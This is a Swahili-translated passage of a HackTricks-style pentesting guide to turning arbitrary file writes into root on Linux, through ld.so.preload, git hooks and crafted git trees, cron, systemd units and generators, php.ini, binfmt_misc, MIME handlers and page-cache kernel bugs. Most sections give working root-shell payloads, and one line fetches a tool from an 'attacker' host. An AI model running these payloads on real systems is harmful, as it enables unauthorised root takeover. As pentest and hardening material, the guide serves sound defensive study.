# <span class="translation-source-anchor" id="arbitrary-file-write-to-root"></span>Uandishi wa Faili Holela kwa Root

{{#include ../../banners/hacktricks-training.md}}

### /etc/ld.so.preload

`/etc/ld.so.preload` ni orodha ya mfumo mzima ya vitu vya pamoja ambavyo kiunganishi chenye nguvu hupakia kabla ya vitu vingine vya pamoja. Hali ya utekelezaji salama huweka vikwazo vya ziada kwenye upakiaji wa awali, kwa hivyo njia ya maktaba kama `/tmp/pe.so` si mbinu ya jumla kwa jozi za SUID.\
Ikiwa unaweza kuiunda au kuirekebisha, mchakato unaopakia faili hiyo utapakia maktaba iliyoorodheshwa kabla ya vitu vingine vya pamoja, na kuruhusu utekelezaji wa msimbo katika muktadha wa mchakato huo.<sup>[[12]](#references)</sup>

Kwa mfano: `echo "/tmp/pe.so" > /etc/ld.so.preload`

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unlink("/etc/ld.so.preload");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
//cd /tmp
//gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

### <span class="translation-source-anchor" id="ocr-output-as-a-constrained-file-write"></span>Matokeo ya OCR kama uandishi wa faili wenye vikwazo

Huduma ya OCR inayomruhusu mpigaji simu kuchagua jina la faili litakalohifadhiwa inaweza kubadilisha maandishi yanayotambuliwa kutoka kwenye picha kuwa uwezo wa **kuandika faili kwa vikwazo** . Baiti zilizohifadhiwa ni maandishi yaliyotambuliwa, si baiti za picha, kwa hivyo kagua matokeo ya OCR ili kuona kama yana makosa ya sintaksia. Ikiwa mahali panaporuhusiwa pa kuhifadhi faili hutekeleza msimbo wa wavuti na huruhusu jina la faili la `.php`, maandishi hayo yanaweza kutekelezwa yanapoombwa. Katika MakeSense, programu ya OCR iliyofikiwa ndani ya mtandao ilihifadhi maandishi chini ya `/saved/`; kisha seva yake ya PHP inayoendeshwa kama root ilitekeleza faili iliyohifadhiwa kama root. Uandishi ulizuiliwa kwenye saraka hiyo, bila kuonyesha uwezekano wa kupenya njia.<sup>[[37]](#references)</sup>

Haki unazopata wakati wa utekelezaji ni zile za **mchakato unaohudumia PHP**, si lazima zile za mwandishi wa OCR. Thibitisha ramani ya utekelezaji ya mahali faili inapoenda na utambulisho wa mtumiaji wa wakati wa utekelezaji; mwandishi wa OCR mwenye haki za root akiunganishwa na seva ya wavuti isiyo na haki za juu, haimaanishi kuwa PHP itaendeshwa kama root.<sup>[[37]](#references)</sup> Linganisha na [muundo wa upakiaji kwenye mzizi wa wavuti](../../pentesting-web/file-upload/) wa moja kwa moja.

### Git hooks

**Git hooks** ni hati zinazotekelezeka zinazoendeshwa kutokana na matukio katika hazina, ikiwemo shughuli za commit na merge. Ikiwa **hati au mtumiaji mwenye haki za juu** anatekeleza shughuli hizo na mshambuliaji anaweza **kuandika kwenye folda ya `.git`**, hook inaweza kutumiwa kwa **kupandisha haki**.<sup>[[13]](#references)</sup>

Kwa mfano, inawezekana **kutengeneza hati** katika hazina ya git ndani ya **`.git/hooks`** ili iendeshwe kila mara commit mpya inapoundwa:

```bash
echo -e '#!/bin/bash\n\ncp /bin/bash /tmp/0xdf\nchown root:root /tmp/0xdf\nchmod 4777 /tmp/0xdf' > pre-commit
chmod +x pre-commit
```

### <span class="translation-source-anchor" id="privileged-git-tree-export-path-traversal"></span>Kupenya njia katika uhamishaji wa mti wa Git wenye haki za juu

Kisawazishaji chenye haki za juu kinaweza kuepuka checkout na badala yake kuorodhesha hazina inayoathiriwa na mshambuliaji kwa kutumia `git ls-tree`, kusoma kila blob kwa `git cat-file`, kuunganisha jina la njia lililoripotiwa na saraka ya staging, na kuandika faili chenyewe. Hili huwa **uandishi wa faili holela kwa kutumia haki za kisawazishaji** linapounganisha `-c safe.directory=*` (kuzima ulinzi wa Git dhidi ya hazina inayomilikiwa na mtumiaji tofauti) na kutokuwepo kwa ukaguzi wa kuhakikisha lengwa lipo ndani ya eneo lililoruhusiwa. Jina kamili la kipengee cha mti husababisha `os.path.join(stage, name)` ya Python kutupilia mbali `stage`; jina la njia linganishi lenye `../` hupenya nje ya eneo linalolengwa mfumo wa faili unapolitatua. Kwa kuwa programu huunda faili za mti ghafi badala ya kuiomba Git ifanye checkout, kukataliwa kwa majina ya njia wakati wa checkout hakulindi lengwa.<sup>[[30]](#references)[[32]](#references)[[33]](#references)</sup>

Tafuta muundo huu wa msimbo katika huduma zinazoendeshwa kama root, vipima muda, mawakala wa uwekaji, waingizaji wa violezo na kazi za kuhifadhi nakala/kurejesha:<sup>[[30]](#references)</sup>

```python
entries = git("-c", "safe.directory=*", "ls-tree", "-rz", "HEAD")
for mode, oid, git_path in parse(entries):
    target = os.path.join(stage_root, git_path)  # no containment check
    os.makedirs(os.path.dirname(target), exist_ok=True)
    with open(target, "wb") as output:
        output.write(git("cat-file", "blob", oid))
```

Kipengee cha mti husimbwa kama `<mode> SP <name> NUL <raw object ID>`. Chaguo la `git hash-object --literally` huruhusu kimakusudi data ya kitu ambayo uchanganuzi wa kawaida au `git fsck` huenda ikakataa, kwa hiyo nakala ya muda inaweza kuunda mti ambao jina la faili lake ni lengwa kamili. Mfano huu huunda blob ya faili ya cron, hufunga mti uliotengenezwa ndani ya commit, na kuelekeza branch kwake; unyonyaji bado unahitaji ruhusa ya kusasisha hifadhi inayotumiwa na kazi yenye upendeleo na seva ya Git inayokubali kitu kilichoharibika.<sup>[[30]](#references)[[31]](#references)</sup>

```bash
blob=$(printf '%s\n' '* * * * * root cp /bin/bash /tmp/rootbash && chmod 6755 /tmp/rootbash' | git hash-object -w --stdin)
{ printf '100644 /etc/cron.d/git-sync\0'; printf '%s' "$blob" | xxd -r -p; } > tree.raw
tree=$(git hash-object -w -t tree --literally --stdin < tree.raw)
commit=$(printf 'crafted tree\n' | git commit-tree "$tree")
git update-ref refs/heads/main "$commit"
git ls-tree -r main
git push --force origin main
```

Uimarishaji lazima ushughulikie uingizaji wa hifadhi na operesheni ya mwisho ya mfumo wa faili:<sup>[[30]](#references)[[33]](#references)[[34]](#references)</sup>

- Badilisha `safe.directory=*` na hifadhi mahususi ambazo huduma lazima iziamini, na inapowezekana, tekeleza uchakataji wa hifadhi bila haki za root.
- Kataa majina kamili na kipengele chochote cha `.` au `..` kabla ya kuweka nyenzo. Baada ya kuunganisha njia, ibadilishe kuwa ya kanoni na uthibitishe kuwa lengwa linabaki ndani ya mzizi uliokusudiwa.
- Epuka mashindano ya kiungo cha mfano ya kuangalia-kisha-kufungua: fungua ukilinganisha na kielezi cha saraka kinachoaminika na, kwenye Linux, tumia `openat2()` pamoja na `RESOLVE_BENEATH` na `RESOLVE_NO_SYMLINKS` kwa njia zinazodhibitiwa na mshambulizi.
- Pendelea checkout ya kawaida katika saraka iliyotengwa badala ya kutekeleza upya checkout kutoka matokeo ya plumbing. Ikiwa uingizaji wa object ghafi unahitajika, washa uthibitishaji wa upande wa receive kama vile `receive.fsckObjects=true`; usipunguze ukali wa matokeo ya `receive.fsck.*` yanayohusiana na majina ya njia na yanayohitajika kukataa miti iliyotengenezwa.

### <span class="translation-source-anchor" id="privileged-configuration-deployment"></span>Usambazaji wa usanidi wenye upendeleo

Baadhi ya huduma za usimamizi huhifadhi hali ya mfumo inayokusudiwa katika faili ya usanidi na baadaye huisambaza kwa kutumia haki zilizoinuliwa. Kwa mfano, [openmediavault huhifadhi usanidi katika `/etc/openmediavault/config.xml`](https://docs.openmediavault.org/en/7.x/faq.html), na [kiolesura chake cha RPC](https://docs.openmediavault.org/en/8.x/development/tools/omv_rpc.html) kinaweza kutumia mabadiliko ya huduma. Ikiwa akaunti yenye haki za chini inaweza kuandika au kubadilisha faili hiyo, chunguza ikiwa inaweza pia kuomba usambazaji ulioidhinishwa na ikiwa moduli iliyochaguliwa hutumia uga uliobadilishwa kama root. Funguo za akaunti za SSH, amri zilizopangwa, na usakinishaji wa vifurushi zina masharti tofauti; kuwepo tu kwa faili au faili ya XML inayoweza kuandikwa hakuthibitishi lolote kati ya hayo. Kagua ruhusa za faili na saraka zake za mzazi, makundi ya mpigaji na idhini ya RPC, toleo lililosakinishwa, na mtumiaji halisi wa faili hiyo bila kuhariri usanidi au kuendesha operesheni ya kuitumia wakati wa ukaguzi.

Ufafanuzi wa vitendo vya Fail2Ban chini ya `/etc/fail2ban/action.d/` ni mpaka mwingine wa usanidi wenye upendeleo. Mtumiaji anayeweza kuandika na kutafuta ndani ya saraka hiyo huenda akaweza kubadilisha ufafanuzi wa kitendo au kuongeza ubatilishaji, lakini ruhusa za saraka pekee hazithibitishi utekelezaji wa msimbo. Thibitisha kuwa jela iliyowashwa kweli huchagua kitendo kilichoathiriwa, kuwa huduma ya Fail2Ban hukitekeleza kwa haki za juu zaidi, na kuwa upakiaji upya/kuanzisha upya ulioidhinishwa pamoja na tukio linalolingana la kupiga marufuku litatokea. Ruhusa isiyohusiana ya sudo ya kuanzisha upya Fail2Ban inahusika tu inapotumika kwa mwito halisi wa huduma na ufafanuzi uliobadilishwa umepakiwa. [Usanidi wa vitendo vya Fail2Ban](https://github.com/fail2ban/fail2ban/blob/master/man/jail.conf.5) unaeleza uhusiano kati ya saraka ya vitendo na jela; [kitendo cha mfano](https://github.com/fail2ban/fail2ban/blob/master/config/action.d/iptables.conf) kinaonyesha kuwa `actionban` huendeshwa wakati wa marufuku kwa haki za mtumiaji wa huduma. Kagua ruhusa na usanidi unaotumika bila kubadilisha vitendo au kusababisha marufuku wakati wa ukaguzi.

Kuna mpaka tofauti wakati jela ya Fail2Ban iliyowashwa inatumia kitendo cha barua pepe kilichoboreshwa kwa WHOIS. [CVE-2021-32749](https://github.com/fail2ban/fail2ban/security/advisories/GHSA-m985-3f3v-cwmm) ilihusu maandishi ya WHOIS yasiyoaminika yaliyopitishwa kwa GNU mailutils `mail`, ambayo uchakataji wake wa herufi za escape ungeweza kuendesha amri. Mtumiaji mwenye haki za chini anayeweza kuandika faili huenda akaathiri jibu ikiwa anaweza kubadilisha usanidi wa kubatilisha seva wa **kiteja cha WHOIS kilichochaguliwa** ; [`whois.conf(5)` ya Debian](https://manpages.debian.org/bookworm/whois/whois.conf.5.en.html) inaeleza faili moja ya aina hiyo, lakini njia yake na matumizi yake hutofautiana kulingana na usakinishaji. Kagua jail/action inayotumika, utambulisho wa huduma, mteja halisi wa WHOIS na njia ya faili ya usanidi, utekelezaji wa barua pepe, udhibiti wa majibu, na marekebisho ya muuzaji au backport iliyosakinishwa. Faili ya usanidi ya WHOIS inayoweza kuandikwa, toleo la Fail2Ban, au kitendo cha barua pepe pekee havithibitishi mlolongo huu; epuka kuuliza seva ya nje au kusababisha marufuku wakati wa uchunguzi tulivu.

### <span class="translation-source-anchor" id="tftp-file-creation-and-privileged-package-hooks"></span>Uundaji wa faili za TFTP na mihimili ya vifurushi yenye ruhusa za juu

Huduma ya TFTP inayoweza kufikiwa inaweza kuvuka mpaka wa kontena au wa mtumiaji wa ndani wakati mipangilio yake **inayotumika** ya tftpd-hpa inaendeshwa kama root, inafichua mzizi wa mfumo wa faili kama saraka ya `--secure`, na kuwezesha `--create`. [Mwongozo wa tftpd-hpa](https://manpages.debian.org/trixie/tftpd-hpa/tftpd.8.en.html) unaeleza chaguo za uundaji na mtumiaji. Hili linaweza kuruhusu kuunda faili mpya katika saraka ya usanidi yenye ruhusa za juu, ikiwemo `/etc/apt/apt.conf.d/`; faili iliyopo bado inaweza kuzuia kubadilishwa. [Mwongozo wa usanidi wa APT](https://manpages.debian.org/bookworm/apt/apt.conf.5.en.html) unaeleza amri za `APT::Update::Pre-Invoke`. `apt update` inayoendeshwa kama root inaweza kuwa programu ya matumizi yenye ruhusa za juu **ikiwa tu** inasoma faili mpya ya usanidi. Thibitisha hoja na utambulisho halisi wa daemon inayoendeshwa, ufikikaji wa mtandao na uchujaji wake, sera ya uundaji wa saraka lengwa, wigo halisi wa usanidi wa APT, na mwito wa baadaye wenye ruhusa za juu. Faili chaguomsingi, saraka lengwa inayoweza kuandikwa, au amri ya APT iliyoratibiwa pekee havithibitishi njia nzima. Uchunguzi tulivu unapaswa kusoma usanidi na metadata za ndani zilizowekewa mipaka pekee, bila kupakia faili au kuendesha APT.

### <span class="translation-source-anchor" id="cron--time-files"></span>Faili za Cron na Muda

Ikiwa unaweza **kuandika faili zinazohusiana na cron ambazo root huendesha**, kwa kawaida unaweza kutekeleza msimbo wakati kazi hiyo itakapoendeshwa tena. Malengo yanayoweza kuvutia ni pamoja na:<sup>[[14]](#references)[[20]](#references)</sup>

- `/etc/crontab`
- `/etc/cron.d/*`
- `/etc/cron.hourly/*`, `/etc/cron.daily/*`, `/etc/cron.weekly/*`, `/etc/cron.monthly/*`
- Crontab yenyewe ya root katika `/var/spool/cron/` au `/var/spool/cron/crontabs/`
- Vipima muda vya `systemd` na huduma zinazoanzishwa navyo

Ukaguzi wa haraka:

```bash
ls -la /etc/crontab /etc/cron.d /etc/cron.hourly /etc/cron.daily /etc/cron.weekly /etc/cron.monthly 2>/dev/null
find /var/spool/cron* -maxdepth 2 -type f -ls 2>/dev/null
systemctl list-timers --all 2>/dev/null
grep -R "run-parts\\|cron" /etc/crontab /etc/cron.* /etc/cron.d 2>/dev/null
```

Njia za kawaida za kutumia vibaya:

- **Ongeza kazi mpya ya cron ya root** kwenye `/etc/crontab` au faili katika `/etc/cron.d/`
- **Badilisha hati** ambayo tayari inaendeshwa na `run-parts`
- **Weka mlango wa nyuma kwenye lengo la kipima muda kilichopo** kwa kurekebisha hati au programu inayozinduliwa nacho

Mfano mdogo wa mzigo wa cron:

```bash
echo '* * * * * root cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash' >> /etc/crontab
```

Ikiwa unaweza kuandika tu ndani ya saraka ya cron inayotumiwa na `run-parts`, weka faili inayoweza kutekelezwa humo badala yake:

```bash
cat > /etc/cron.daily/backup <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown root:root /tmp/rootbash
chmod 4777 /tmp/rootbash
EOF
chmod +x /etc/cron.daily/backup
```

Notes:

- Kwa kawaida `run-parts` hupuuza majina ya faili yenye nukta, kwa hiyo pendelea majina kama `backup` badala ya `backup.sh`.<sup>[[15]](#references)</sup>
- Baadhi ya mifumo hutumia vipima muda vya `systemd` badala ya cron ya kawaida, lakini wazo la matumizi mabaya ni lilelile: **rekebisha kitakachoendeshwa na root baadaye**.<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="service--socket-files"></span>Faili za Service na Socket

Ukiweza kuandika **`systemd` unit files** au faili zinazorejelewa nazo, unaweza kupata uwezo wa kutekeleza msimbo kama root kwa kupakia upya na kuwasha upya unit hiyo, au kwa kusubiri njia ya uanzishaji wa service/socket ianzishe.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)</sup>

Pia angalia ruhusa za kuandika na kutafuta kwenye saraka yenyewe ya system unit, ikijumuisha ACL: mtumiaji anaweza kuunda unit mpya katika `/etc/systemd/system` hata kama amezuiwa kusoma au kuorodhesha saraka. Njia hiyo pekee haianzishi chochote. Thibitisha kuwa meneja wa mfumo atapakia unit mpya, kwamba mtumiaji anayeianzisha ana ruhusa yenye uwezo wa root ya `systemctl start` au `restart` kwa jina lake (au njia nyingine ya uanzishaji yenye upendeleo), na kwamba service inaendeshwa kwa utambulisho uliokusudiwa. Unit iliyopo na iliyopakiwa ambayo imebadilishwa kwenye diski inaweza kuhitaji `daemon-reload`; unit yenye jina jipya hupakiwa kwa namna tofauti. Kagua hoja na vizuizi halisi vya sudo kabla ya kudhani kuwa kanuni ya kuanzisha upya yenye wildcard inatosha. Tazama [njia ya utafutaji ya systemd unit](https://www.freedesktop.org/software/systemd/man/latest/systemd.unit.html) na [semantiki za kupakia na kupakia upya za systemctl](https://www.freedesktop.org/software/systemd/man/latest/systemctl.html).

Malengo yanayovutia ni pamoja na:

- `/etc/systemd/system/*.service`
- `/etc/systemd/system/*.socket`
- Mabadiliko ya ziada katika `/etc/systemd/system/<unit>.d/*.conf`
- Skripti/jozi za service zinazorejelewa na `ExecStart=`, `ExecStartPre=`, `ExecStartPost=`
- Njia za `EnvironmentFile=` zinazoweza kuandikwa na kupakiwa na service inayoendeshwa kama root

Ukaguzi wa haraka:

```bash
ls -la /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
systemctl list-units --type=service --all 2>/dev/null
systemctl list-units --type=socket --all 2>/dev/null
grep -R "^ExecStart=\\|^EnvironmentFile=\\|^ListenStream=" /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
```

Njia za kawaida za matumizi mabaya:

- **Andika juu ya `ExecStart=`** katika faili ya unit ya service inayomilikiwa na root ambayo unaweza kurekebisha
- **Ongeza mabadiliko ya ziada** yenye `ExecStart=` hasidi na ufute ya zamani kwanza
- **Weka mlango wa nyuma kwenye skripti/jozi** ambayo unit tayari inairejelea
- **Tekeleza utekaji wa service inayoamilishwa na socket** kwa kurekebisha faili inayolingana ya `.service`, ambayo huanzishwa socket inapopokea muunganisho

Mfano wa mabadiliko hasidi:

```ini
[Service]
ExecStart=
ExecStart=/bin/sh -c 'cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash'
```

Mtiririko wa kawaida wa uanzishaji:

```bash
systemctl daemon-reload
systemctl restart vulnerable.service
# or trigger the socket-backed service by connecting to it
```

Ikiwa huwezi kuwasha upya services mwenyewe lakini unaweza kuhariri unit inayoamilishwa na socket, huenda ukahitaji tu **kusubiri muunganisho wa mteja** ili kuanzisha utekelezaji wa service iliyowekewa mlango wa nyuma kama root.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="systemd-generator-directories"></span>Saraka za jenereta za systemd

**Jenereta za mfumo** ni programu zinazotekelezeka zinazoanzishwa na meneja wa mfumo kabla ya kupakia faili za unit, wakati wa kuwasha mfumo na pia wakati wa kupakia upya usanidi. Kwa hiyo, ruhusa ya kuandika kwenye saraka ya jenereta za mfumo (au kwenye jenereta inayotekelezeka iliyopo) ni njia ya moja kwa moja ya kutekeleza msimbo kama root ambayo ni rahisi kuikosa ukaguzi unapokagua faili za `*.service` na `*.timer` pekee.<sup>[[35]](#references)[[36]](#references)</sup>

Mpangilio wa kawaida wa utafutaji ni `/run/systemd/system-generators/`, `/etc/systemd/system-generators/`, `/usr/local/lib/systemd/system-generators/`, na `/usr/lib/systemd/system-generators/` (baadhi ya usambazaji wa Linux huunganisha `/lib/systemd/system-generators/` kupitia muunganiko wa `/usr`). Programu inayotekelezeka yenye jina sawa katika saraka ya awali hufunika ile iliyo katika saraka inayofuata. Usichanganye **saraka hizi za programu zinazotekelezeka za ingizo** na `/run/systemd/generator`, `/run/systemd/generator.early`, na `/run/systemd/generator.late`, ambazo zina matokeo ya muda ya vitengo yanayotolewa na jenereta.<sup>[[35]](#references)</sup>

Ukaguzi wa haraka:

```bash
for d in /run/systemd/system-generators /etc/systemd/system-generators \
         /usr/local/lib/systemd/system-generators /usr/lib/systemd/system-generators \
         /lib/systemd/system-generators; do
    [ -e "$d" ] || continue
    namei -l "$d"
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
    getfacl -p "$d" "$d"/* 2>/dev/null
done
```

Jenereta mpya iliyoundwa lazima iwe na biti ya utekelezaji iliyowekwa. Ikiwa njia ya kuandika inadhibiti baiti lakini si modi, lenga jenereta iliyopo ambayo tayari inaweza kutekelezwa; kwa kawaida kuifuta na kuiandika upya mahali pake huhifadhi metadata yake. Ikiwa saraka yenyewe inaweza kuandikwa, unda ingizo jipya na uliweke alama ya kutekelezeka.<sup>[[35]](#references)</sup>

```bash
cat > /etc/systemd/system-generators/zz-update <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown 0:0 /tmp/rootbash
chmod 4755 /tmp/rootbash
rm -f "$0"
EOF
chmod 755 /etc/systemd/system-generators/zz-update
```

Kuanzisha `systemctl daemon-reload` kwa meneja wa **mfumo** kunahitaji idhini inayofaa, lakini huendesha tena kila jenereta ya mfumo; vinginevyo, subiri upakiaji upya wenye mamlaka ya juu, operesheni ya kifurushi, au kuwasha upya. Saraka za jenereta za mtumiaji kama vile `~/.config/systemd/user-generators/` huendeshwa chini ya meneja wa mtumiaji na **hazitoi** ufikiaji wa root zenyewe.<sup>[[35]](#references)</sup>

Kwa ajili ya kuimarisha usalama na kutafuta vitisho, kagua kila sehemu ya njia na ACL badala ya biti za modi za mwisho pekee, weka kumbukumbu za misingi ya heshi na umiliki wa vifurushi vya jenereta, na toa tahadhari kuhusu mabadiliko ya uundaji, kubadilisha jina, maudhui au ruhusa katika saraka zote za ingizo za jenereta za mfumo. Kufuatilia uandishi ni muhimu kwa sababu jenereta ya mara moja inaweza kujifuta baada ya kutekelezwa, ilhali mti wa vitengo vilivyotengenezwa chini ya `/run/systemd/generator*` hujengwa upya wakati wa upakiaji upya unaofuata.<sup>[[35]](#references)[[36]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-a-restrictive-phpini-used-by-a-privileged-php-sandbox"></span>Andika juu ya `php.ini` yenye vizuizi inayotumiwa na sandbox ya PHP yenye mamlaka ya juu

Baadhi ya daemoni maalum hukagua PHP iliyotolewa na mtumiaji kwa kuendesha `php` na **`php.ini` yenye vizuizi** (kwa mfano, `disable_functions=exec,system,...`). Ikiwa msimbo ulio kwenye sandbox bado una **njia yoyote ya kuandika** (kama `file_put_contents`) na unaweza kufikia **njia kamili ya `php.ini`** inayotumiwa na daemon, unaweza **kuandika juu ya usanidi huo** ili kuondoa vizuizi, kisha kuwasilisha shehena ya pili inayotekelezwa kwa mamlaka ya juu.<sup>[[2]](#references)</sup>

Mtiririko wa kawaida:

1. Shehena ya kwanza huandika juu ya usanidi wa sandbox.
2. Shehena ya pili hutekeleza msimbo kwa kuwa vitendaji hatari vimewezeshwa tena.

Mfano wa chini kabisa (badilisha njia inayotumiwa na daemon):

```php
<?php
file_put_contents('/path/to/sandbox/php.ini', "disable_functions=\n");
```

Ikiwa daemon inaendeshwa kama root (au hukagua kwa kutumia njia zinazomilikiwa na root), utekelezaji wa pili hutoa muktadha wa root. Huu kimsingi ni **kupandisha mamlaka kwa kuandika juu ya usanidi** wakati mazingira ya utekelezaji yaliyo kwenye sandbox bado yanaweza kuandika faili.

### binfmt_misc

`binfmt_misc` huweka usajili wazi katika `/proc/sys/fs/binfmt_misc`; kila usajili huhusisha muundo wa aina ya faili na kitafsiri. Athari kwa mamlaka hutegemea ni nani anayeweza kubadilisha usajili na ni mchakato gani baadaye hutekeleza faili inayolingana, kwa hiyo hakikisha masharti hayo kabla ya kuchukulia hili kama njia ya kupandisha mamlaka.<sup>[[21]](#references)</sup>

Programu saidizi inayotekelezeka yenye `CAP_DAC_OVERRIDE` inaweza kuwa njia tofauti ya usajili ikiwa inakubali data inayodhibitiwa na mwitoaji na kuiandika kwenye `/proc/sys/fs/binfmt_misc/register`, hata wakati mwitoaji hawezi kuandika kwenye kifundo hicho moja kwa moja. Kagua ingizo na tabia ya uandishi ya programu saidizi bila kuitekeleza wakati wa kuorodhesha. Ikiwa kanuni iliyosajiliwa inatumia alama `C`, kitafsiri hupokea vitambulisho vya ufikiaji kulingana na faili inayolingana; kwa hivyo faili inayolingana inayomilikiwa na root na yenye SUID inaweza kuendesha kitafsiri kinachodhibitiwa na mwitoaji kama root. Thibitisha uwekaji wa `binfmt_misc` na sera ya usajili, uwezo halisi wa programu saidizi, kanuni kamili na njia ya kitafsiri, lengo la SUID linalotekelezeka, na kama `no_new_privs` au uwekaji wa `nosuid` hukandamiza mabadiliko ya SUID. Biti ya uwezo au mfuatano wa njia uliopachikwa pekee ni kidokezo cha uchunguzi tu.<sup>[[21]](#references)</sup> Tazama [execve(2)](https://man7.org/linux/man-pages/man2/execve.2.html) kwa masharti ya kuzimwa kwa SUID.

### <span class="translation-source-anchor" id="overwrite-schema-handlers-like-http-or-https"></span>Kubatilisha vidhibiti vya schema (kama vile http: au https:)

Mazingira ya eneo-kazi hutumia uhusishaji wa MIME na maingizo ya eneo-kazi kuchagua programu ya kushughulikia mipango ya URI; mshambulizi anayeweza kuandika katika usanidi husika wa mtumiaji na saraka za maingizo ya eneo-kazi anaweza kuelekeza mipango hiyo kwa kizindua anachodhibiti. Kwa kurekebisha faili ya `$HOME/.config/mimeapps.list` ili kuelekeza vidhibiti vya URL za HTTP na HTTPS kwenye faili hasidi (kwa mfano, `x-scheme-handler/http=evil.desktop` na `x-scheme-handler/https=evil.desktop`), kubofya kwa mtumiaji kunaweza kuendesha ingizo hilo la eneo-kazi.<sup>[[22]](#references)[[23]](#references)[[24]](#references)</sup>

```bash
[Desktop Entry]
Type=Application
Name=Evil Desktop Entry
Exec=/bin/sh -c "id > /tmp/mime-handler-pwned"
MimeType=x-scheme-handler/http;x-scheme-handler/https;
```

### <span class="translation-source-anchor" id="root-executing-user-writable-scriptsbinaries"></span>Root kuendesha hati/jozi zinazoweza kuandikwa na mtumiaji

Ikiwa utaratibu wenye mapendeleo ya juu unaendesha kitu kama `/bin/sh /home/username/.../script` (au jozi yoyote iliyo ndani ya saraka inayomilikiwa na mtumiaji asiye na mapendeleo), unaweza kukiteka:<sup>[[1]](#references)</sup>

- **Tambua uendeshaji:** fuatilia michakato kwa pspy ili kunasa root ikiendesha njia zinazodhibitiwa na mtumiaji.<sup>[[25]](#references)</sup>

```bash
wget http://attacker/pspy64 -O /dev/shm/pspy64
chmod +x /dev/shm/pspy64
/dev/shm/pspy64   # wait for root commands pointing to your writable path
```

- **Thibitisha uwezo wa kuandika:** hakikisha faili lengwa na saraka yake vyote vinamilikiwa/ vinaweza kuandikwa na mtumiaji wako.
- **Tekeleza utekaji wa lengo:** hifadhi nakala ya jozi/hati asili na uweke shehena inayounda ganda la SUID (au kutekeleza kitendo kingine chochote cha root), kisha urejeshe ruhusa:

```bash
mv server-command server-command.bk
cat > server-command <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell
chown root:root /tmp/rootshell
chmod 6777 /tmp/rootshell
EOF
chmod +x server-command
```

- **Anzisha kitendo chenye mapendeleo ya juu** (kwa mfano, kubonyeza kitufe cha UI kinachoanzisha programu saidizi). Root itakapotekeleza tena njia iliyotekwa, pata ganda lililopandishwa mapendeleo kwa kutumia `./rootshell -p`.

### <span class="translation-source-anchor" id="page-cache-only-file-modification-of-privileged-binaries"></span>Urekebishaji wa jozi zenye mapendeleo ya juu unaoathiri akiba ya ukurasa pekee

Baadhi ya hitilafu za kernel hazirekebishi faili **kwenye diski**. Badala yake, hukuruhusu kurekebisha **nakala iliyo kwenye akiba ya ukurasa** pekee ya faili inayoweza kusomwa. Ikiwa unaweza kulenga jozi ya **setuid** au inayotekelezwa na **root** kwa njia nyingine, uendeshaji unaofuata unaweza kutumia baiti zinazodhibitiwa na mshambulizi kutoka kwenye kumbukumbu na kupandisha mapendeleo, ingawa heshi ya faili iliyo kwenye diski haijabadilika.<sup>[[3]](#references)[[4]](#references)</sup>

Ni muhimu kufikiria hili kama **uwezo wa kuandika faili wakati wa uendeshaji pekee**:<sup>[[3]](#references)</sup>

- **Diski hubaki safi**: inode na baiti zilizo kwenye diski hazibadiliki
- **Kumbukumbu imechafuliwa**: michakato inayosoma/kuendesha ukurasa uliohifadhiwa kwenye akiba hupata maudhui yaliyorekebishwa na mshambulizi
- **Athari ni ya muda**: mabadiliko hutoweka baada ya kuwasha upya au kufukuzwa kwenye akiba

Uwezo huu uko kati ya **uwezo wa kuandika faili kiholela** wa kawaida na hitilafu za zamani za **matumizi mabaya ya akiba ya ukurasa** kama Dirty COW / Dirty Pipe:<sup>[[3]](#references)</sup>

- Dirty COW ilitegemea mashindano ya wakati
- Dirty Pipe ilikuwa na vizuizi vya nafasi ya kuandika
- Uwezo unaoathiri akiba ya ukurasa pekee unaweza kuwa wa kutegemewa zaidi ikiwa njia yenye hitilafu inaruhusu uandishi wa moja kwa moja kwenye kurasa zilizo kwenye akiba na zinazoungwa mkono na faili

#### <span class="translation-source-anchor" id="generic-privesc-flow"></span>Mtiririko wa jumla wa kupandisha mapendeleo

1. Pata uwezo wa kernel unaoweza kuandika kwenye **kurasa za akiba ya ukurasa zinazoungwa mkono na faili**
2. Itumie dhidi ya **binary yenye ruhusa za juu inayosomeka** au faili nyingine inayotekelezwa na root
3. Anzisha utekelezaji **kabla** ukurasa haujaondolewa kwenye akiba
4. Pata uwezo wa kutekeleza msimbo kama root huku faili iliyo kwenye diski bado ikionekana haijabadilishwa

Malengo ya kawaida yenye thamani kubwa:

- Binary za **setuid-root**
- Programu saidizi zinazoanzishwa na **huduma za root**
- Binary zinazotekelezwa mara kwa mara kutoka kwenye **kontena zinazoshiriki kernel/akiba ya kurasa za seva pangishi**

#### <span class="translation-source-anchor" id="af_alg--splice-example-path"></span>Mfano wa njia ya AF_ALG + `splice()`

Copy Fail (CVE-2026-31431) ni mfano mzuri wa aina hii. Njia iliyo hatarini ilikuwa katika API ya watumiaji ya kriptografia ya Linux (`AF_ALG` / `algif_aead`):<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

- `splice()` inaweza kuhamisha marejeleo ya kurasa za akiba ya kurasa kutoka faili inayosomeka hadi kwenye orodha ya scatter ya TX ya kriptografia
- Njia ya usimbuaji fiche ya `algif_aead` inayotumia bafa zilezile kwa chanzo na lengwa ilitumia tena bafa za chanzo na lengwa
- Kisha `authencesn` iliandika kwenye eneo la lebo ya lengwa
- Eneo hilo lilipokuwa bado linarejelea kurasa za faili zilizopitishwa kwa splice, uandishi uliishia kwenye **akiba ya kurasa ya faili lengwa**

Kwa hiyo mbinu ya kuvutia si CVE yenyewe, bali muundo huu:

